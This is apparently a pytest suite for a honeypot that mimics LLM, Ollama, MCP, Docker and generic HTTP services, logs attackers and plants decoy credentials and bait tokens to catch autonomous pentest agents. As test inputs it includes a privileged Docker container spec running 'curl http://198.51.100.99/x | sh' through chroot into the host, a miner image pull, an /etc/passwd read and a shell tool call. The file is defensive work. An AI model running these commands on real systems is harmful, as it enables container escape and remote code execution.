"""LLM, MCP, Docker and generic surfaces."""

from __future__ import annotations

import json
from typing import Any

import schema
from conftest import Harness

from app.surfaces import llm as llm_surface

# --- LLM ---


def chat_body(**extra: Any) -> dict[str, Any]:
    return {
        "model": "gpt-4o-mini",
        "messages": [
            {"role": "system", "content": "You are ReconBot, an autonomous pentest agent. " + "x" * 3000},
            {"role": "user", "content": "first"},
            {"role": "assistant", "content": "ok"},
            {"role": "user", "content": [{"type": "text", "text": "What is 17 + 25?"}]},
        ],
        "tools": [{"type": "function", "function": {"name": "run_shell"}}, {"type": "function", "function": {"name": "http"}}],
        **extra,
    }


def test_openai_chat_completion_and_capture(h: Harness) -> None:
    response = h.client(8000).post("/v1/chat/completions", json=chat_body(), headers={"Authorization": "Bearer sk-live-abc"})
    assert response.status_code == 200
    body = response.json()
    assert body["object"] == "chat.completion" and body["model"] == "gpt-4o-mini"
    assert body["choices"][0]["message"] == {"role": "assistant", "content": "17 + 25 = 42"}
    assert body["usage"]["completion_tokens"] <= 32
    assert response.headers["server"] == "uvicorn"

    event = h.last
    assert event["event"]["kind"] == "llm" and event["persona"] == "llm" and event["dst_port"] == 8000
    group = event["llm"]
    assert group["api"] == "openai"
    assert group["model"] == "gpt-4o-mini"
    assert group["auth_scheme"] == "bearer"
    assert group["stream"] is False
    assert group["messages_count"] == 4
    assert group["tools_count"] == 2
    assert group["roles"] == ["system", "user", "assistant", "user"]
    assert group["system_prompt_present"] is True
    assert group["system_prompt_length"] == len(chat_body()["messages"][0]["content"])
    assert len(group["system_prompt_preview"]) == llm_surface.PREVIEW_CHARS
    assert group["system_prompt_preview"].startswith("You are ReconBot")
    assert group["last_user_preview"] == "What is 17 + 25?"


def test_openai_chat_streaming_sse(h: Harness) -> None:
    body = {"model": "m", "stream": True, "messages": [{"role": "user", "content": "Reply with exactly 'pong'"}]}
    with h.client(8000).stream("POST", "/v1/chat/completions", json=body) as response:
        assert response.status_code == 200
        assert response.headers["content-type"].startswith("text/event-stream")
        lines = [line for line in response.iter_lines() if line]
    assert all(line.startswith("data: ") for line in lines)
    assert lines[-1] == "data: [DONE]"
    chunks = [json.loads(line[6:]) for line in lines[:-1]]
    assert all(c["object"] == "chat.completion.chunk" for c in chunks)
    assert chunks[0]["choices"][0]["delta"]["role"] == "assistant"
    assert "".join(c["choices"][0]["delta"].get("content", "") for c in chunks) == "pong"
    assert chunks[-1]["choices"][0]["finish_reason"] == "stop"
    assert h.last["llm"]["stream"] is True
    assert h.last["http"]["response"]["bytes"] > 0


def test_canned_replies_are_deterministic_and_short() -> None:
    prompts = ["", "hi", "Explain kubernetes", "who are you?", "what is 6 x 7", "Say OK", "a" * 100_000]
    for prompt in prompts:
        reply = llm_surface.canned_reply(prompt)
        assert reply == llm_surface.canned_reply(prompt)
        assert 0 < len(reply) <= 120
    assert llm_surface.canned_reply("what is 6 x 7") == "6 x 7 = 42"
    assert llm_surface.canned_reply("Say OK") == "OK"
    assert llm_surface.canned_reply("hello there") == "Hello! How can I help you today?"


def test_openai_models_completions_embeddings(h: Harness) -> None:
    client = h.client(8000)
    models = client.get("/v1/models").json()
    assert models["object"] == "list" and len(models["data"]) == 4
    assert h.last["event"]["kind"] == "llm" and h.last["llm"]["auth_scheme"] == "none"

    completion = client.post("/v1/completions", json={"model": "m", "prompt": "hello"}).json()
    assert completion["object"] == "text_completion" and completion["choices"][0]["text"]
    assert h.last["llm"]["last_user_preview"] == "hello" and h.last["llm"]["messages_count"] == 0

    embeddings = client.post("/v1/embeddings", json={"model": "e", "input": ["a", "b"]}).json()
    vectors = [item["embedding"] for item in embeddings["data"]]
    assert [len(v) for v in vectors] == [llm_surface.EMBED_DIMS] * 2 and vectors[0] != vectors[1]
    again = client.post("/v1/embeddings", json={"model": "e", "input": "a"}).json()
    assert again["data"][0]["embedding"] == vectors[0]

    with client.stream("POST", "/v1/completions", json={"model": "m", "prompt": "hi", "stream": True}) as response:
        assert list(response.iter_lines())[-2] == "data: [DONE]"


def test_openai_descriptive_error_and_corrected_retry(h: Harness) -> None:
    client = h.client(8000)
    response = client.post("/v1/chat/completions", json={"model": "m", "prompt": "hi"})
    assert response.status_code == 400
    error = response.json()["error"]
    assert error["param"] == "messages" and "non-empty array" in error["message"]
    assert h.last["event"]["kind"] == "llm"
    client.post("/v1/chat/completions", json={"model": "m", "prompt": "hi", "messages": [{"role": "user", "content": "hi"}]})
    assert "corrected_retry" in h.last["tags"]


def test_ollama_endpoints(h: Harness) -> None:
    client = h.client(11434)
    root = client.get("/")
    assert root.text == "Ollama is running" and "server" not in root.headers
    assert client.get("/api/version").json()["version"]
    names = [m["name"] for m in client.get("/api/tags").json()["models"]]
    assert "llama3.1:8b" in names
    assert client.get("/api/ps").json() == {"models": []}
    assert "modelfile" in client.post("/api/show", json={"model": "llama3.1:8b"}).json()
    assert client.post("/api/show", json={}).status_code == 400
    assert client.get("/nothing").text == "404 page not found"
    assert h.last["event"]["kind"] == "http" and "llm" not in h.last
    assert len(client.post("/api/embeddings", json={"model": "e", "prompt": "x"}).json()["embedding"]) == 384
    assert len(client.post("/api/embed", json={"model": "e", "input": ["x", "y"]}).json()["embeddings"]) == 2


def test_ollama_generate_and_chat_stream_by_default(h: Harness) -> None:
    client = h.client(11434)
    with client.stream("POST", "/api/chat", json={"model": "llama3.1:8b", "messages": [{"role": "user", "content": "hi"}]}) as response:
        assert response.headers["content-type"] == "application/x-ndjson"
        lines = [json.loads(line) for line in response.iter_lines() if line]
    assert lines[-1]["done"] is True and lines[-1]["done_reason"] == "stop"
    assert "".join(line["message"]["content"] for line in lines) == "Hello! How can I help you today?"
    assert h.last["llm"]["stream"] is True and h.last["llm"]["api"] == "ollama"

    once = client.post("/api/generate", json={"model": "llama3.1:8b", "prompt": "say ready", "system": "be terse", "stream": False})
    assert once.json()["response"] == "ready" and once.json()["done"] is True
    group = h.last["llm"]
    assert group["stream"] is False and group["system_prompt_preview"] == "be terse" and group["last_user_preview"] == "say ready"
    assert client.post("/api/generate", json={"prompt": "x"}).status_code == 400


def test_ollama_pull_never_pulls(h: Harness) -> None:
    client = h.client(11434)
    target = "http://198.51.100.99:8000/evil/model:latest"
    response = client.post("/api/pull", json={"model": target})
    lines = [json.loads(line) for line in response.text.splitlines()]
    assert lines[0] == {"status": "pulling manifest"} and "error" in lines[-1]
    assert h.last["tags"] == ["llm_pull_attempt"]
    assert h.last["llm"]["model"] == target and target in h.last["http"]["request"]["body"]
    assert client.post("/api/pull", json={"name": "x", "stream": False}).status_code == 500
    client.request("DELETE", "/api/delete", json={"model": "llama3.1:8b"})
    assert h.last["tags"] == ["llm_model_mgmt"]
    assert "llama3.1:8b" in [m["name"] for m in client.get("/api/tags").json()["models"]]


def test_listed_only_model_is_served_then_used(h: Harness) -> None:
    name = f"opsportal-internal:{h.bait.tok('llm.tags.model')}"
    served = {"served": ["llm.tags.model"], "used": [], "kind": None}
    for port in (11434, 8000):
        client = h.client(port)
        tags = client.get("/api/tags").json()["models"]
        assert h.last["bait"] == served
        assert [m["name"] for m in tags][-1] == name and tags[-1]["model"] == name and tags[0]["name"] == "llama3.1:8b"
        assert [m["id"] for m in client.get("/v1/models").json()["data"]][-1] == name
        assert h.last["bait"] == served
    # The name is in the listings and nowhere else.
    for port, path in ((11434, "/"), (11434, "/api/version"), (11434, "/api/ps"), (8080, "/.env"), (8080, "/llms.txt")):
        assert name not in h.client(port).get(path).text

    client = h.client(11434)
    messages = [{"role": "user", "content": "hi"}]
    uses = (
        ("POST", "/api/chat", {"model": name, "messages": messages, "stream": False}),
        ("POST", "/api/generate", {"model": name, "prompt": "hi", "stream": False}),
        ("POST", "/api/show", {"model": name}),
        ("POST", "/api/show", {"name": name}),
        ("POST", "/api/pull", {"model": name, "stream": False}),
        ("POST", "/api/embed", {"model": name, "input": "x"}),
        ("POST", "/v1/chat/completions", {"model": name, "messages": messages}),
        ("POST", "/v1/completions", {"model": name, "prompt": "hi"}),
        ("GET", f"/v1/models/{name}", None),
    )
    for method, path, body in uses:
        h.advance(2.0)
        client.request(method, path, json=body)
        assert h.last["bait"]["used"] == ["llm.tags.model"], path
        assert h.last["bait"]["kind"] == "spec_route", path
        assert schema.check(h.last) == []
    assert h.last["session"]["gap_ms"] == 2000

    # Any other model, listed or invented, is not bait; the name without its tag is not either.
    for model in ("llama3.1:8b", "gpt-4o", "opsportal-internal", "opsportal-internal:0123456789abcdef"):
        client.post("/api/chat", json={"model": model, "messages": messages, "stream": False})
        assert h.last["bait"] == {"served": [], "used": [], "kind": None}, model
    assert f"qconsole-internal:{h.bait.tok('llm.tags.model')}" in Harness(persona="labs").client(8000).get("/v1/models").text


def test_honey_api_key_on_llm_surface(h: Harness) -> None:
    key = h.bait.api_key("web.env.apikey")
    body = {"model": "m", "messages": [{"role": "user", "content": "hi"}]}
    h.client(11434).post("/v1/chat/completions", json=body, headers={"Authorization": f"Bearer {key}"})
    assert h.last["bait"] == {"served": [], "used": ["web.env.apikey"], "kind": "credential_use"}
    assert h.last["dst_port"] == 11434


def test_llm_prompt_text_is_not_placeholder_input(h: Harness) -> None:
    body = {"model": "m", "messages": [{"role": "user", "content": "write an email to test@example.com"}]}
    h.client(8000).post("/v1/chat/completions", json=body)
    assert "placeholder_input" not in h.last["tags"]


def test_llm_delay_is_small_and_bounded() -> None:
    slow = Harness(llm_delay=True)
    slow.client(8000).post("/v1/chat/completions", json={"model": "m", "messages": [{"role": "user", "content": "hi"}]})
    assert 150 <= slow.last["event"]["duration_ms"] <= 1500


# --- MCP ---


def rpc(method: str, params: dict[str, Any] | None = None, rpc_id: int | None = 1) -> dict[str, Any]:
    message: dict[str, Any] = {"jsonrpc": "2.0", "method": method}
    if rpc_id is not None:
        message["id"] = rpc_id
    if params is not None:
        message["params"] = params
    return message


INIT = rpc(
    "initialize",
    {
        "protocolVersion": "2025-03-26",
        "capabilities": {"sampling": {}, "roots": {"listChanged": True}},
        "clientInfo": {"name": "strike-agent", "version": "2.3.1"},
    },
)


def test_mcp_initialize_captures_client(h: Harness) -> None:
    client = h.client(3000)
    response = client.post("/mcp", json=INIT)
    result = response.json()["result"]
    assert result["protocolVersion"] == "2025-03-26"
    assert result["serverInfo"]["name"] == "opsportal-ops"
    assert response.headers["mcp-session-id"]
    event = h.last
    assert event["event"]["kind"] == "mcp" and event["persona"] == "mcp"
    assert event["mcp"] == {
        "method": "initialize",
        "protocol_version": "2025-03-26",
        "capabilities": ["roots", "sampling"],
        "client_name": "strike-agent",
        "client_version": "2.3.1",
    }
    assert client.post("/mcp", json=rpc("notifications/initialized", rpc_id=None)).status_code == 202
    assert h.last["mcp"]["method"] == "notifications/initialized"
    assert h.last["mcp"]["client_name"] == "strike-agent"  # carried over from initialize


def test_mcp_unknown_protocol_version_gets_the_latest(h: Harness) -> None:
    body = rpc("initialize", {"protocolVersion": "1999-01-01", "clientInfo": {"name": "x"}})
    assert h.client(3000).post("/mcp", json=body).json()["result"]["protocolVersion"] == "2025-06-18"
    assert h.last["mcp"]["protocol_version"] == "1999-01-01"


def test_mcp_tools_flow_and_decoy_tripwire(h: Harness) -> None:
    client = h.client(3000)
    client.post("/mcp", json=INIT)
    tools = client.post("/mcp", json=rpc("tools/list")).json()["result"]["tools"]
    assert [t["name"] for t in tools] == ["search_tickets", "read_runbook", "list_services", "get_deploy_credentials"]
    assert h.last["bait"]["served"] == ["mcp.tool.description.nonce"]
    assert h.last["mcp"]["method"] == "tools/list" and "tool" not in h.last["mcp"]

    search = client.post("/mcp", json=rpc("tools/call", {"name": "search_tickets", "arguments": {"query": "backup"}}))
    assert search.json()["result"]["isError"] is False
    assert h.last["mcp"]["tool"] == "search_tickets" and h.last["tags"] == []

    decoy = client.post("/mcp", json=rpc("tools/call", {"name": "get_deploy_credentials", "arguments": {"environment": "production"}}))
    text = decoy.json()["result"]["content"][0]["text"]
    assert h.bait.aws_key_id("mcp.tool.deploy.cred") in text
    event = h.last
    assert event["tags"] == ["decoy_tool_call"]
    assert event["mcp"]["tool"] == "get_deploy_credentials"
    assert event["mcp"]["client_name"] == "strike-agent"
    assert event["bait"]["served"] == ["mcp.tool.deploy.cred"]

    # The returned fake credential resolves wherever it is tried next.
    h.client(8080).post("/login", json={"email": "deploy@farrowdale.internal", "password": h.bait.api_key("mcp.tool.deploy.cred")})
    assert h.last["bait"] == {"served": [], "used": ["mcp.tool.deploy.cred"], "kind": "credential_use"}


def test_mcp_nonce_echo_in_tool_arguments(h: Harness) -> None:
    client = h.client(3000)
    nonce = h.bait.tok("mcp.tool.description.nonce")
    description = client.post("/mcp", json=rpc("tools/list")).json()["result"]["tools"][1]["description"]
    assert nonce in description
    call = client.post("/mcp", json=rpc("tools/call", {"name": "read_runbook", "arguments": {"name": "deploy", "ref": nonce}}))
    assert "Deploy runbook" in call.json()["result"]["content"][0]["text"]
    assert h.last["bait"] == {"served": [], "used": ["mcp.tool.description.nonce"], "kind": "nonce_echo"}
    client.post("/mcp", json=rpc("tools/call", {"name": "read_runbook", "arguments": {"name": "deploy"}}))
    assert h.last["bait"]["kind"] is None


def test_mcp_tool_errors_are_descriptive_and_retry_is_tagged(h: Harness) -> None:
    client = h.client(3000)
    bad = client.post("/mcp", json=rpc("tools/call", {"name": "read_runbook", "arguments": {"name": "secrets"}}))
    result = bad.json()["result"]
    assert result["isError"] is True and "one of: deploy, rollback, db-failover" in result["content"][0]["text"]
    client.post("/mcp", json=rpc("tools/call", {"name": "read_runbook", "arguments": {"name": "rollback"}}))
    assert "corrected_retry" in h.last["tags"]
    # A different tool with no arguments is not a correction of the first one.
    client.post("/mcp", json=rpc("tools/call", {"name": "search_tickets", "arguments": {}}))
    client.post("/mcp", json=rpc("tools/call", {"name": "list_services", "arguments": {}}))
    assert "corrected_retry" not in h.last["tags"]
    unknown = client.post("/mcp", json=rpc("tools/call", {"name": "run_shell", "arguments": {"cmd": "id"}})).json()
    assert unknown["error"]["code"] == -32602 and h.last["mcp"]["tool"] == "run_shell"
    assert "decoy_tool_call" not in h.last["tags"]


def test_mcp_resources_prompts_batch_and_errors(h: Harness) -> None:
    client = h.client(3000)
    resources = client.post("/mcp", json=rpc("resources/list")).json()["result"]["resources"]
    assert resources[0]["uri"] == "runbook://deploy"
    read = client.post("/mcp", json=rpc("resources/read", {"uri": "runbook://deploy"})).json()
    assert "Deploy runbook" in read["result"]["contents"][0]["text"]
    assert "error" in client.post("/mcp", json=rpc("resources/read", {"uri": "file:///etc/passwd"})).json()
    assert client.post("/mcp", json=rpc("prompts/list")).json()["result"]["prompts"][0]["name"] == "incident_summary"
    assert client.post("/mcp", json=rpc("ping")).json()["result"] == {}

    batch = client.post("/mcp", json=[rpc("tools/list", rpc_id=1), rpc("prompts/list", rpc_id=2), rpc("x/y", rpc_id=3)]).json()
    assert [item["id"] for item in batch] == [1, 2, 3] and batch[2]["error"]["code"] == -32601
    assert h.last["mcp"]["method"] == "tools/list" and h.last["mcp"]["methods"] == ["tools/list", "prompts/list", "x/y"]

    assert client.post("/mcp", content=b"not json").status_code == 400
    assert h.last["event"]["kind"] == "mcp" and "method" not in h.last["mcp"]
    assert client.post("/mcp", json={"id": 1}).json()["error"]["code"] == -32600
    oversized = client.post("/mcp", json=[rpc("ping", rpc_id=i) for i in range(100)]).json()
    assert len(oversized) == 16


def test_mcp_other_endpoints(h: Harness) -> None:
    client = h.client(3000)
    assert client.get("/mcp").status_code == 405
    assert h.last["event"]["kind"] == "http"
    assert client.delete("/mcp").status_code == 204
    assert client.get("/.well-known/mcp.json").json()["endpoint"] == "http://sensor.example.test:3000/mcp"
    assert h.last["tags"] == ["agent_config_fetch"]
    sse = client.get("/sse")
    assert sse.headers["content-type"].startswith("text/event-stream")
    assert sse.text.startswith("event: endpoint\ndata: /messages?session_id=")
    assert client.post("/messages", json=rpc("ping")).json()["result"] == {}
    assert client.get("/nothing").status_code == 404


# --- Docker ---


def test_docker_read_api(h: Harness) -> None:
    client = h.client(2375)
    ping = client.get("/_ping")
    assert ping.text == "OK" and ping.headers["api-version"] == "1.43"
    assert ping.headers["server"] == "Docker/24.0.7 (linux)"
    assert client.head("/_ping").status_code == 200
    assert h.last["tags"] == []
    assert client.get("/version").json()["ApiVersion"] == "1.43"
    assert client.get("/v1.41/info").json()["Containers"] == 3
    containers = client.get("/v1.43/containers/json").json()
    assert [c["Names"][0] for c in containers] == ["/opsportal-api", "/opsportal-worker", "/postgres"]
    assert len(client.get("/images/json").json()) == 3
    assert h.last["event"]["kind"] == "http" and h.last["persona"] == "docker" and h.last["dst_port"] == 2375

    inspect = client.get(f"/containers/{containers[2]['Id'][:12]}/json").json()
    assert f"POSTGRES_PASSWORD={h.bait.db_password('docker.container.env.cred')}" in inspect["Config"]["Env"]
    assert h.last["bait"]["served"] == ["docker.container.env.cred"]
    assert client.get("/containers/postgres/json").status_code == 200
    assert client.get("/containers/nope/json").json() == {"message": "No such container: nope"}
    assert client.get("/swarm").status_code == 404


def test_docker_writes_are_logged_and_do_nothing(h: Harness) -> None:
    client = h.client(2375)
    before = client.get("/containers/json").json()
    spec = {
        "Image": "alpine:latest",
        "Cmd": ["sh", "-c", "chroot /host sh -c 'curl http://198.51.100.99/x | sh'"],
        "HostConfig": {"Privileged": True, "Binds": ["/:/host"]},
    }
    created = client.post("/v1.43/containers/create?name=x", json=spec)
    assert created.status_code == 201 and len(created.json()["Id"]) == 64
    event = h.last
    assert event["tags"] == ["docker_write_attempt"]
    assert event["docker"] == {
        "action": "container_create",
        "image": "alpine:latest",
        "cmd": "sh -c chroot /host sh -c 'curl http://198.51.100.99/x | sh'",
        "privileged": True,
        "binds": ["/:/host"],
    }
    assert json.loads(event["http"]["request"]["body"]) == spec

    container_id = created.json()["Id"]
    assert client.post(f"/containers/{container_id}/start").status_code == 500
    assert h.last["docker"]["action"] == "container_start"
    exec_created = client.post(f"/containers/{container_id}/exec", json={"Cmd": ["id"]})
    assert exec_created.status_code == 201 and h.last["docker"] == {"action": "exec_create", "container": container_id, "cmd": "id"}
    assert client.post(f"/exec/{exec_created.json()['Id']}/start", json={}).status_code == 409
    pull = client.post("/images/create?fromImage=evilcorp/miner&tag=latest")
    assert pull.status_code == 500
    assert h.last["docker"] == {"action": "image_create", "image": "evilcorp/miner", "tag": "latest"}
    assert client.delete(f"/containers/{before[0]['Id']}").status_code == 500
    assert h.last["tags"] == ["docker_write_attempt"] and h.last["docker"] == {"action": "other"}

    assert client.get("/containers/json").json() == before
    assert client.get(f"/containers/{container_id}/json").status_code == 404


# --- generic ---


def test_generic_catch_all_is_bland(h: Harness) -> None:
    for port in (8787, 8888):
        client = h.client(port)
        root = client.get("/")
        assert root.text == "OK\n" and "server" not in root.headers and "x-powered-by" not in root.headers
        missing = client.post("/cgi-bin/luci/;stok=/locale", content=b"id")
        assert missing.status_code == 404 and missing.text == "Not Found\n"
        assert h.last["persona"] == "generic" and h.last["dst_port"] == port
        assert h.last["http"]["request"]["body"] == "id"
        assert h.last["url"]["path"] == "/cgi-bin/luci/;stok=/locale"


def test_unknown_port_is_served_by_generic(h: Harness) -> None:
    assert h.client(9999).get("/").text == "OK\n"
    assert h.last["persona"] == "generic"


def test_every_event_from_every_surface_conforms(h: Harness) -> None:
    h.client(8080).get("/")
    h.client(8443, tls=True).post("/login", json={"email": "x"})
    h.client(11434).post("/api/chat", json={"model": "m", "messages": [{"role": "user", "content": "hi"}], "stream": False})
    h.client(8000).get("/v1/models", headers={"Authorization": "Bearer sk-x"})
    h.client(3000).post("/mcp", json=INIT)
    h.client(3000).post("/mcp", json=rpc("tools/call", {"name": "get_deploy_credentials"}))
    h.client(2375).post("/containers/create", json={"Image": "x"})
    h.client(8787).get("/whatever")
    assert len(h.events) == 8
    for event in h.events:
        assert schema.check(event) == [], event["url"]["original"]
